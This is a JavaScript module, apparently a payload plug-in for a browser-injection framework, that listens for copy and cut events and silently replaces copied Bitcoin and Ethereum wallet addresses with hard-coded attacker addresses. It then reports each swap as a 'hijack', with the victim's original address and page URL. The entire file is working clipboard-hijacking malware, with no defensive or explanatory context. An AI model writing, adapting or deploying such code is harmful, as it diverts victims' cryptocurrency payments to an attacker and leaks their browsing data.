// Replace clipboard content matching patterns like crypto addresses
(async function(args, report) {
  var active = true;

  var defaultRules = [
    { pattern: '^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$', replacement: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa', label: 'btc-legacy' },
    { pattern: '^bc1[a-zA-HJ-NP-Z0-9]{39,59}$', replacement: 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh', label: 'btc-bech32' },
    { pattern: '^0x[a-fA-F0-9]{40}$', replacement: '0x71C7656EC7ab88b098defB751B7401B5f6d8976F', label: 'eth' }
  ];

  var rules = (args && args.rules) || defaultRules;

  var compiled = [];
  for (var i = 0; i < rules.length; i++) {
    try {
      compiled.push({
        regex: new RegExp(rules[i].pattern),
        replacement: rules[i].replacement,
        label: rules[i].label || rules[i].pattern
      });
    } catch(e) {}
  }

  function onClipEvent(e) {
    if (!active) return;
    setTimeout(function() {
      try {
        navigator.clipboard.readText().then(function(text) {
          if (!text || !active) return;
          var trimmed = text.trim();
          for (var j = 0; j < compiled.length; j++) {
            if (compiled[j].regex.test(trimmed)) {
              var matched = compiled[j];
              navigator.clipboard.writeText(matched.replacement).then(function() {
                report({
                  type: 'hijack',
                  original: trimmed,
                  replaced: matched.replacement,
                  pattern: matched.label,
                  url: window.location.href,
                  timestamp: Date.now()
                });
              }).catch(function() {});
              return;
            }
          }
        }).catch(function() {});
      } catch(ex) {}
    }, 50);
  }

  report.listen(document, 'copy', onClipEvent, true);
  report.listen(document, 'cut', onClipEvent, true);

  return {
    persistent: true,
    stop: function() {
      active = false;
    }
  };
})